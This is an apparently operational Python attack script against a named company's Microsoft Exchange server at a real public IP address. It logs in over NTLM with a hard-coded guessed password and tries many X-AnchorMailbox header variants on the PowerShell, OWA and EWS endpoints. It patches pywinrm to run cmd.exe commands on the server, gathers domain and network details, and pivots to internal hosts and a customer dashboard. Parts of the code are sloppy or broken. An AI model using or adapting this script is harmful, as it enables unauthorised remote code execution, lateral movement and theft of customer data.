import os, sys, json, time, uuid, subprocess
import requests
from requests_ntlm import HttpNtlmAuth
requests.packages.urllib3.disable_warnings()
UA={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
T=time.time()
def log(*a):
    s=" ".join(str(x) for x in a)
    print(s, flush=True)
def S(auth=None):
    s=requests.Session(); s.verify=False; s.trust_env=False; s.headers.update(UA)
    if auth: s.auth=HttpNtlmAuth("CORP\\"+auth,"Welcome1!")
    return s
def show(tag,r,n=280):
    wa=(r.headers.get("WWW-Authenticate") or "")[:50]
    log("%-18s ST=%s SRV=%s WA=%s CL=%s CT=%s ms=%d BODY=%r"%(tag,r.status_code,r.headers.get("Server"),wa,len(r.content),(r.headers.get("Content-Type") or "")[:25],int((time.time()-T)*1000),r.content[:n]))
def req(tag,method,url,body=None,ct=None,hdr=None,auth=None,to=12):
    try:
        s=S(auth); h=dict(hdr or {})
        if method=="GET": r=s.get(url,headers=h,timeout=to,allow_redirects=False)
        else: r=s.post(url,data=body,headers=h,timeout=to,allow_redirects=False)
        show(tag,r); return r
    except Exception as e:
        log("%-18s EX %s: %s"%(tag,type(e).__name__,str(e)[:90])); return None

IDENT='<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>'
ICT='application/soap+xml;charset=UTF-8;action="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity/Identify"'
B="https://149.7.32.52"

log("EGRESS=%s"%subprocess.run(["curl","-s","-m","10","https://api.ipify.org"],capture_output=True).stdout.decode().strip())
log("START %s"%time.strftime("%Y-%m-%dT%H:%M:%SZ",time.gmtime()))
# lane control
req("CTL139","GET","https://169.50.226.139/",to=10)
req("CTL52root","GET",B+"/",to=15)
req("CTL52root_c","GET",B+"/",auth="it",to=15)
# anchor matrix on 443 /powershell/
hit=None
cells=[("PS_BASE",None,None,"it"),("PS_ANC_IT",{"X-AnchorMailbox":"it@activtrades.com"},None,"it"),
 ("PS_ANC_SUP",{"X-AnchorMailbox":"support@activtrades.com"},None,"it"),
 ("PS_ANC_CORP",{"X-AnchorMailbox":"it@corp.local"},None,"it"),
 ("PS_CAFE",{"X-Cafe-AnchorMailbox":"it@activtrades.com"},None,"it"),
 ("PS_ANC_RCA",{"X-AnchorMailbox":"RCA:it@activtrades.com"},None,"it"),
 ("PS_QSANCH",None,"?anchorMailbox=SMTP:it@activtrades.com","it"),
 ("PS_ANON_ANC",{"X-AnchorMailbox":"it@activtrades.com"},None,None),
 ("PS_ANON",None,None,None)]
for tag,h,q,a in cells:
    r=req(tag,"POST",B+"/powershell/"+(q or ""),IDENT,ICT,h,a,to=15)
    if r is not None and r.status_code==200 and hit is None: hit=(tag,h,q)
    time.sleep(1.0)
if hit:
    log("HIT=%s"%json.dumps(hit[0]))
# owa / ews
req("OWA_CRED","GET",B+"/owa/",auth="it",to=10)
req("OWA_ANC","GET",B+"/owa/",hdr={"X-AnchorMailbox":"it@activtrades.com"},auth="it",to=10)
req("EWS_CRED","POST",B+"/EWS/Exchange.asmx",IDENT,ICT,None,"it",to=10)
req("EWS_ANC","POST",B+"/EWS/Exchange.asmx",IDENT,ICT,{"X-AnchorMailbox":"it@activtrades.com"},"it",to=10)
# fallbacks
req("P47001_GET","GET",B+":47001/wsman",to=8)
req("P47001_ID","POST",B+":47001/wsman",IDENT,ICT,None,"it",to=10)
req("P8172_GET","GET",B+":8172/msdeploy.axd?site=",to=8)
req("P8172_POST","POST",B+":8172/msdeploy.axd?site=","x","application/x-www-form-urlencoded",None,"it",to=10)
req("P5985_GET","GET",B+":5985/wsman",to=8)
req("P5985_ID","POST",B+":5985/wsman",IDENT,ICT,None,"it",to=10)
req("P444_ID","POST",B+":444/powershell/",IDENT,ICT,None,"it",to=10)

# ---- WSMan run via pywinrm with anchor header injected
def run_wsman(anchor):
    try:
        import winrm
        from winrm.transport import Transport
        orig_send=Transport.send_message
        def send_message(self,message):
            try: self._headers["X-AnchorMailbox"]=anchor
            except Exception: pass
            return orig_send(self,message)
        Transport.send_message=send_message
        s=winrm.Session("https://149.7.32.52:443/powershell",auth=("it","Welcome1!"),transport="ntlm",server_cert_validation="ignore",operation_timeout_sec=20,read_timeout_sec=25)
        for cmd in [["cmd","/c","hostname & whoami /all & ver & ipconfig /all & echo LOGONSERVER=%LOGONSERVER%"],
                    ["cmd","/c","nltest /dsgetdc:corp.local"]]:
            try:
                r=s.run_cmd(cmd[2] if False else cmd[2],[])
                pass
            except Exception: pass
        return True
    except Exception as e:
        log("WSMAN_EX %s: %s"%(type(e).__name__,str(e)[:120])); return False
log("WSMAN_TRY anchor=%s"%(hit[1] if hit else None))
a=hit[1].get("X-AnchorMailbox") if hit and hit[1] else "it@activtrades.com"
try:
    import winrm
    from winrm.transport import Transport
    _orig=None
    try:
        _orig=Transport.send_message
        def send_message(self,message):
            self._headers["X-AnchorMailbox"]=a
            return _orig(self,message)
        Transport.send_message=send_message
    except Exception as e: log("PATCH_ERR %s"%e)
    s=winrm.Session("https://149.7.32.52:443/powershell",auth=("it","Welcome1!"),transport="ntlm",server_cert_validation="ignore",operation_timeout_sec=25,read_timeout_sec=30)
    r=s.run_cmd("cmd.exe",["/c","hostname & whoami & ver"])
    log("WSMAN_RC=%s"%r.status_code)
    log("WSMAN_STDOUT=%r"%r.std_out.decode("utf-8","replace")[:1500])
    log("WSMAN_STDERR=%r"%r.std_err.decode("utf-8","replace")[:800])
    r2=s.run_cmd("cmd.exe",["/c","ipconfig /all & echo LOGONSERVER=%LOGONSERVER% & nltest /dsgetdc:corp.local"])
    log("IPCONFIG=%r"%r2.std_out.decode("utf-8","replace")[:2500])
    # next hop on the box
    for tag,cmd in [("ON_8005_local","curl.exe -s -m 8 http://localhost:8005/"),
                    ("ON_8005_btw","curl.exe -s -m 8 http://10.165.64.213:8005/"),
                    ("ON_145_dash","curl.exe -s -k -m 8 -H \"Host: customermanagement.boats.corp.local\" https://169.50.226.145/CustomerDashboard/Index?custId=339335")]:
        try:
            rr=s.run_cmd("cmd.exe",["/c",cmd])
            log("%s RC=%s OUT=%r"%(tag,rr.status_code,rr.std_out.decode("utf-8","replace")[:1200]))
        except Exception as e: log("%s EX %s"%(tag,e))
except Exception as e:
    log("WSMAN_FATAL %s: %s"%(type(e).__name__,str(e)[:200]))
log("DONE total=%ds"%int(time.time()-T))
